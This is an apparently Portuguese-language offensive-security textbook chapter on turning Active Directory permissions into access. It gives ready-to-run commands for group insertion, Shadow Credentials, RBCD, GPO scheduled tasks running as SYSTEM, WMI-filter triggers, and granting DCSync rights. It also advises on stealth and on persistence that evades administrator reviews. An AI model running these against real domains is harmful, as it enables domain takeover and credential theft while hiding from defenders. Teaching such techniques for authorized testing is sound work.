# 16. De uma permissão a um acesso

## O método

O capítulo [3](../como-o-ad-funciona/permissoes.md) mostrou como as permissões funcionam. Este mostra a conversão: dado um direito sobre um objeto, **no que ele se transforma**.

O raciocínio tem sempre três passos:

<figure><img src="../../.gitbook/assets/ad-fig-81.svg" alt="O método para avaliar qualquer permissão encontrada na enumeração"><figcaption><p>O método para avaliar qualquer permissão encontrada na enumeração</p></figcaption></figure>


## Sobre um grupo

O atributo que importa é `member`. Quem pode escrevê-lo se coloca no grupo e herda tudo o que o grupo tem.

<figure><img src="../../.gitbook/assets/ad-fig-82.svg" alt="Controle sobre um grupo é, na prática, ter os direitos do grupo"><figcaption><p>Controle sobre um grupo é, na prática, ter os direitos do grupo</p></figcaption></figure>

Detalhe que sempre pega: os grupos entram no PAC quando o TGT é emitido. **Depois de se adicionar, é preciso um TGT novo** (novo logon, ou descartar os tickets).

### Na prática: entrar em um grupo

O módulo ActiveDirectory, da Microsoft, resolve: é assinado, existe em qualquer ambiente administrado e a alteração é uma escrita comum no diretório.

```powershell
Add-ADGroupMember -Identity AdminsServidores -Members ana -Verbose
# descartar os tickets antigos, para o próximo TGT já trazer o grupo
klist purge
# conferir o que o grupo dá: aqui, administrador de um servidor
winrs -r:srv-files cmd
```

Ao terminar, saia do grupo. Uma entrada nova em um grupo administrativo é das primeiras coisas que uma revisão encontra.

## Sobre um usuário

| Abuso | Atributo ou operação | Efeito | Discreto? |
|---|---|---|---|
| **Redefinir a senha** | Direito estendido de troca forçada | Você define uma senha e entra | Não: o dono perde o acesso |
| **Shadow Credentials** | `msDS-KeyCredentialLink` | Você autentica com a sua chave | Sim |
| **Atribuir um SPN** | `servicePrincipalName` | A conta passa a ser alvo de Kerberoasting | Depende de a senha ser fraca |
| **Script de logon** | `scriptPath` | Código executa quando o usuário fizer logon | Depende de o usuário entrar |
| **Vincular a uma dMSA** | Atributos de sucessão | A dMSA herda os privilégios da conta | Detectável no DC |

Prefira sempre a forma que não destrói nada. Redefinir a senha de uma conta em uso avisa o dono e pode derrubar um serviço.

### Na prática: usar o controle sobre um usuário

Cada linha da tabela tem a sua ferramenta. O **keycred** é um binário que grava uma chave pública na conta alvo e gera o certificado correspondente. O **PowerView** é um script PowerShell de enumeração que também escreve atributos e redefine senhas. O módulo ActiveDirectory faz a escrita dos atributos de sucessão.

```powershell
# Shadow Credentials: acrescenta uma chave sua à conta (o restante está no capítulo 8)
keycred.exe add -u BR.ACME.LOCAL/ana --aes-key <chave aes256 da ana> -t svc-conexao --dc dc-br01.br.acme.local
# SPN, script de logon ou outro atributo comum: a mesma escrita genérica
Set-DomainObject -Identity svc-conexao -Set @{'<atributo>'='<valor>'} -Verbose
# vínculo com uma dMSA: os dois atributos de sucessão (o restante está no capítulo 7)
Set-ADObject -Identity "<DN da conta alvo>" -Replace @{'msDS-SupersededManagedAccountLink'='<DN da dMSA>'} -Verbose
Set-ADObject -Identity "<DN da conta alvo>" -Add @{'msDS-SupersededServiceAccountState'=2} -Verbose
# em último caso: redefinir a senha
Set-DomainUserPassword -Identity svc-conexao -AccountPassword (ConvertTo-SecureString '<senha nova>' -AsPlainText -Force) -Verbose
```

Para conferir se a chave foi gravada (e, depois, se foi removida), `Get-DomainUser -Identity svc-conexao` mostra o atributo `msDS-KeyCredentialLink`. Em um domínio que não é o seu, os comandos do PowerView recebem `-Domain`.

## Sobre um computador

<figure><img src="../../.gitbook/assets/ad-fig-83.svg" alt="Escrita sobre um objeto de computador leva a administrador daquela máquina por dois caminhos"><figcaption><p>Escrita sobre um objeto de computador leva a administrador daquela máquina por dois caminhos</p></figcaption></figure>

Além disso, o direito de **leitura** sobre o atributo de senha do LAPS, ou todos os direitos estendidos sobre o computador, entrega a senha do administrador local.

### Na prática: usar a escrita sobre um computador

Um comando para cada caminho. Em todos, este é só o passo que usa a permissão; o que vem depois está no capítulo indicado.

```powershell
# RBCD: autorizar uma conta com SPN que você controla a delegar para o alvo (capítulo 6)
Set-ADComputer -Identity srv-files -PrincipalsAllowedToDelegateToAccount pc-ana$ -Verbose
# Shadow Credentials no objeto do computador (capítulo 8)
keycred.exe add -u BR.ACME.LOCAL/ana --aes-key <chave aes256 da ana> -t srv-files$ --dc dc-br01.br.acme.local
# leitura da senha do LAPS (capítulo 7)
Get-LapsADPassword -Identity srv-files -AsPlainText
```

O `Set-ADComputer` **substitui** a lista de contas autorizadas, não acrescenta. Se o atributo já tinha contas, passe todas juntas em uma variável (`$contas = 'pc-ana$','outra$'`), ou você apaga a configuração de alguém. Para conferir a chave gravada, `Get-DomainComputer -Identity srv-files` mostra o atributo.

## Sobre uma GPO

Quem pode editar uma GPO executa código em todos os alvos dela (capítulo [2](../como-o-ad-funciona/group-policy.md)). As edições mais úteis:

| Edição | Efeito |
|---|---|
| **Tarefa agendada imediata** | Um comando roda como SYSTEM em cada máquina alvo |
| **Administrador local** | Uma conta sua vira administradora das máquinas alvo |
| **Script de inicialização ou de logon** | Código na próxima inicialização ou logon |

Três coisas a conferir antes:

- **Onde a GPO está ligada.** OU, domínio ou **Site**? Uma GPO de Site que cubra a sub-rede de um DC roda **no DC**.
- **Que tickets você precisa.** Editar exige escrever no diretório (serviço LDAP) e nos arquivos (serviço de compartilhamento) do DC.
- **Quando terá efeito.** No próximo ciclo de atualização de política.

{% code title="Por que uma GPO ligada a um Site é tão valiosa" %}
```
Site "Matriz"   →   sub-rede 10.0.12.0/24
                         ├─ SRV-FILES   10.0.12.7
                         └─ DC-BR01     10.0.12.1     ← um Domain Controller dentro do Site

GPO ligada ao Site + você pode editá-la
        =  uma tarefa agendada rodando como SYSTEM no Domain Controller
        =  você concede a si mesmo o direito de replicação
```
{% endcode %}

### Na prática: conferir onde uma GPO de Site se aplica

O módulo ActiveDirectory lê os Sites, as GPOs ligadas a eles e as sub-redes. O PowerView mostra quem pode editar a GPO. São consultas comuns ao diretório, feitas como qualquer usuário autenticado.

```powershell
# os Sites, com as GPOs ligadas a cada um (atributo gpLink), e as sub-redes
Get-ADReplicationSite -Server br.acme.local -Properties gpLink
Get-ADReplicationSubnet -Server br.acme.local -Filter *
# que máquinas estão naquela sub-rede: há um Domain Controller entre elas?
Get-ADComputer -Server br.acme.local -Filter * -Properties IPv4Address | Where-Object {$_.IPv4Address -like "10.0.12.*"} | Select Name, IPv4Address
# quem tem permissão de escrita sobre a GPO
Find-InterestingDomainAcl -Domain br.acme.local -SearchBase "CN={<GUID da GPO>},CN=Policies,CN=System,DC=br,DC=acme,DC=local" -ResolveGUIDs
```

Listar GPOs e ver a que OUs estão ligadas está no capítulo [2](../como-o-ad-funciona/group-policy.md).

### Na prática: editar a GPO

O **SharpGPOAbuse** é um binário .NET que edita uma GPO pela linha de comando, nas duas metades dela. A opção `--AddComputerTask` acrescenta uma tarefa agendada imediata, que roda como SYSTEM nas máquinas alvo.

```powershell
SharpGPOAbuse.exe --AddComputerTask --TaskName '<nome da tarefa>' --Author BR\Administrator --Command "cmd.exe" --Arguments "/c <comando>" --GPOName <nome da GPO> --Domain br.acme.local --DomainController dc-br01.br.acme.local --Force
```

A tarefa roda no próximo ciclo de política de cada máquina; um `gpupdate` nela antecipa. Com a senha ou a chave da conta que tem a permissão, um TGT basta, e o Windows pede sozinho os tickets necessários. Quando tudo o que se tem é o TGT protegido de uma sessão (capítulo [15](extracao-de-credenciais.md)), os service tickets são pedidos um a um na máquina onde ele está, e injetados na sua. A ferramenta usa três:

```powershell
Rubeus.exe asktgs /service:LDAP/dc-br01.br.acme.local/br.acme.local /luid:<LUID da sessão> /nowrap
Rubeus.exe asktgs /service:CIFS/dc-br01.br.acme.local/br.acme.local /luid:<LUID da sessão> /nowrap
Rubeus.exe asktgs /service:ldap/dc-br01.br.acme.local /luid:<LUID da sessão> /nowrap
```

Há uma segunda forma de abusar de uma GPO, que dispensa escrever no SYSVOL. Lembre que a GPO tem duas metades (capítulo [2](../como-o-ad-funciona/group-policy.md)). O objeto no diretório guarda **o caminho** onde está a outra metade, no atributo `gPCFileSysPath`:

{% code title="Redirecionando uma GPO para arquivos controlados pelo atacante" %}
```
Normal:      gPCFileSysPath = \\br.acme.local\SYSVOL\br.acme.local\Policies\{GUID}
Alterado:    gPCFileSysPath = \\maquina-do-atacante\compartilhamento\{GUID}

As máquinas alvo passam a buscar as configurações da política no compartilhamento do atacante.
Só é preciso escrita sobre o OBJETO da GPO no diretório, o que pode ser obtido até por NTLM relay.
```
{% endcode %}

## Sobre um filtro WMI

O filtro WMI decide **onde** uma GPO se aplica, e tem permissões próprias (capítulo [2](../como-o-ad-funciona/group-policy.md)). Quem pode editá-lo tem duas jogadas:

- **Afrouxar:** fazer a consulta retornar verdadeiro em mais máquinas, para que uma GPO existente passe a valer nelas.
- **Transformar em gatilho:** trocar a consulta por uma condição que você controla.

A segunda é engenhosa. A consulta WQL pode examinar quase tudo na máquina, inclusive o **log de eventos**:

{% code title="Um filtro WMI usado como gatilho" %}
```
SELECT EventCode FROM Win32_NTLogEvent
WHERE Logfile = 'Security'
  AND EventCode = 4625                         ← falha de logon
  AND Message LIKE '%PalavraCombinada%'        ← um nome de usuário que só você usaria

1. Você tenta entrar na máquina alvo com o usuário "PalavraCombinada" e qualquer senha.
2. O logon falha e gera um evento 4625 com esse nome.
3. Na próxima avaliação de política, a consulta encontra o evento e retorna verdadeiro.
4. A GPO, que antes não se aplicava, passa a se aplicar àquela máquina.
```
{% endcode %}

Se a GPO em questão coloca um grupo seu entre os administradores locais, o filtro era a única coisa que impedia isso.

{% code title="O formato do atributo que guarda a consulta (msWMI-Parm2)" %}
```
1;3;10;120;WQL;root\CIMv2;SELECT EventCode FROM Win32_NTLogEvent WHERE ...;
       │    │   │           └── a consulta
       │    │   └── o namespace onde ela roda
       │    └── a linguagem
       └── o TAMANHO da consulta, em caracteres

Se você altera o texto da consulta, este número precisa ser atualizado, ou o filtro fica inválido.
```
{% endcode %}

### Na prática: reescrever um filtro WMI

Tudo com o PowerView. O filtro é um objeto da classe `msWMI-Som`, guardado em `CN=SOM,CN=WmiPolicy,CN=System` do domínio, e a consulta fica no atributo `msWMI-Parm2`. Encontrar as GPOs que usam filtro está no capítulo [2](../como-o-ad-funciona/group-policy.md).

```powershell
# quem pode escrever nos filtros
Get-DomainObjectAcl -SearchBase "CN=SOM,CN=WmiPolicy,CN=System,DC=br,DC=acme,DC=local" -LDAPFilter "(objectclass=msWMI-Som)" -ResolveGUIDs | ?{$_.ActiveDirectoryRights -like "*WriteProperty*"} | %{ConvertFrom-SID $_.SecurityIdentifier}
# 1. ler o filtro atual; guarde o valor original para restaurar depois
Get-DomainObject -SearchBase "CN=SOM,CN=WmiPolicy,CN=System,DC=br,DC=acme,DC=local" -LDAPFilter "(objectclass=msWMI-Som)" -Properties name,mswmi-name,mswmi-parm2 | fl
# 2. gravar a consulta nova, com o tamanho dela no quarto campo
Set-DomainObject -Identity "{<GUID do filtro>}" -Set @{'mswmi-parm2'="1;3;10;<tamanho>;WQL;root\CIMv2;SELECT EventCode FROM Win32_NTLogEvent WHERE Logfile='Security' AND EventCode=4625 AND Message LIKE '%PalavraCombinada%';"} -Verbose
# 3. depois que a máquina alvo atualizar a política: o logon que falha e serve de gatilho
winrs -r:srv-web -u:PalavraCombinada -p:qualquer cmd
# 4. no ciclo seguinte a GPO se aplica; se ela põe o seu grupo entre os administradores locais, o acesso abre
winrs -r:srv-web cmd
```

Repita o passo 1 depois de gravar, para conferir. A espera entre os passos é o intervalo de atualização de política da máquina alvo.

## Sobre uma OU

- **`CreateChild`:** criar objetos ali. Quem cria é o **dono** do que criou, com controle total. É o que permite criar uma conta de computador para RBCD, ou uma dMSA.
- **Mover objetos:** exige poder apagar na OU de origem e criar na de destino. O objeto movido passa a herdar as permissões da OU nova e a receber as GPOs dela.
- **`GenericAll` com herança:** vale para todos os objetos dentro.

<figure><img src="../../.gitbook/assets/ad-fig-84.svg" alt="Mover um objeto troca as permissões herdadas. Um usuário inalcançável pode se tornar controlável"><figcaption><p>Mover um objeto troca as permissões herdadas. Um usuário inalcançável pode se tornar controlável</p></figcaption></figure>

### Na prática: mover e criar objetos em uma OU

Mover é um comando do módulo ActiveDirectory. Criar depende do que se cria: uma conta de computador sai com o Powermad (capítulo [6](../como-o-ad-funciona/delegacao-kerberos.md)) e uma dMSA com o **SharpSuccessor**, um binário .NET que cria a conta e já grava nela os atributos do abuso (capítulo [7](../como-o-ad-funciona/senhas-gerenciadas.md)). O PowerView grava a ACE que transforma "ser dono" em controle total.

```powershell
# mover: o objeto passa a herdar as ACEs e a receber as GPOs da OU de destino
Move-ADObject -Identity "CN=svc-conexao,OU=Origem,DC=br,DC=acme,DC=local" -TargetPath "OU=Destino,DC=br,DC=acme,DC=local"
# CreateChild: criar uma dMSA na OU, apontando para a conta que ela vai suceder
SharpSuccessor.exe add /impersonate:<conta alvo> /path:"OU=Destino,DC=br,DC=acme,DC=local" /account:ana /name:<nome da dMSA>
# como dono do objeto criado: dar a si mesmo controle total sobre ele
Add-DomainObjectAcl -TargetIdentity "<DN do objeto criado>" -PrincipalIdentity "ana" -Rights All -Verbose
```

## Sobre o objeto do domínio

Os direitos de replicação são ACEs no objeto raiz do domínio. Quem tem `WriteDacl` ali, ou executa código como SYSTEM em um DC, concede esses direitos a qualquer conta. A partir daí essa conta faz DCSync.

Essa é também uma forma clássica de **persistência**: a conta não entra em nenhum grupo privilegiado, então não aparece em nenhuma revisão de "quem é administrador".

### Na prática: conceder e usar o direito de replicação

O **SharpADWS** é um binário .NET que consulta o diretório pelo serviço web do AD, em vez de LDAP (capítulo [12](../as-defesas/operando-sob-defesa.md)); a ação `DCSync` dele lista quem tem os direitos. O `Add-DomainObjectAcl`, do PowerView, grava a ACE. O `Get-ADReplAccount`, do DSInternals, usa o direito (capítulo [15](extracao-de-credenciais.md)).

```powershell
# quem tem o direito hoje
SharpADWS.exe DCSync -action list
# gravar a ACE no objeto do domínio, em uma sessão com WriteDacl sobre ele
Add-DomainObjectAcl -TargetIdentity "DC=br,DC=acme,DC=local" -PrincipalIdentity "ana" -Rights DCSync -Verbose
# a conta beneficiada passa a replicar o que quiser
Get-ADReplAccount -SamAccountName krbtgt -Server dc-br01
```

Com `-Rights DCSync`, o PowerView grava só os direitos de replicação. Também funcionaria com `-Rights All` (controle total sobre o objeto do domínio), mas é mais do que o necessário: quanto menor a ACE, menos ela aparece em uma revisão. Quando o caminho até aqui é executar código como SYSTEM em um DC (a tarefa agendada da seção sobre GPO), o comando da tarefa é um script que grava essa mesma ACE.

## Permissões que cruzam florestas

Tudo neste capítulo vale entre florestas, com as duas observações do capítulo [9](../como-o-ad-funciona/trusts.md):

- o SID de fora pode estar em um **grupo** (aparece como FSP) ou **direto em uma ACL** (não aparece em lugar nenhum além da própria ACL);
- ao enumerar, filtre pelo **SID** e aponte a consulta para o domínio de lá.

### Na prática: achar as suas permissões em outro domínio

Com o PowerView, em dois passos: descobrir o SID da conta e procurar por ele nas ACLs do outro domínio. O filtro é por SID porque o nome da conta não é resolvido do lado de lá.

```powershell
Get-DomainUser -Identity ana | select name,objectsid
Get-DomainObjectAcl -Domain parceiro.local -ResolveGUIDs | ?{$_.SecurityIdentifier -match '<SID da ana>'}
```

Os comandos de abuso deste capítulo também aceitam o domínio de destino: `-Server` no módulo ActiveDirectory e `-Domain` no PowerView. O uso completo entre florestas está no capítulo [17](atravessando-fronteiras.md).

## Escolhendo entre várias opções

Quando um mesmo direito abre mais de um caminho, a ordem de preferência é a do menor impacto:

| Preferência | Tipo de ação | Exemplo |
|---|---|---|
| 1 | **Acrescentar** algo que não atrapalha ninguém | Shadow Credentials; entrada em um grupo |
| 2 | **Configurar** algo novo | RBCD; vínculo de dMSA |
| 3 | **Alterar** algo que outros usam | Editar uma GPO; reescrever um filtro WMI |
| 4 | **Substituir** algo | Redefinir uma senha |

E **desfazer** ao final: remover a chave acrescentada, limpar o atributo de delegação, restaurar o filtro. Além de ser boa prática, evita que a alteração seja descoberta depois.

## Resumo do capítulo

{% hint style="success" %}
**Em uma frase**

Uma permissão vale pelo atributo que ela deixa alterar. Grupo → `member`; usuário → chave ou senha; computador → delegação; GPO e filtro WMI → execução onde se aplicam; OU → o que está dentro; domínio → replicação.
{% endhint %}
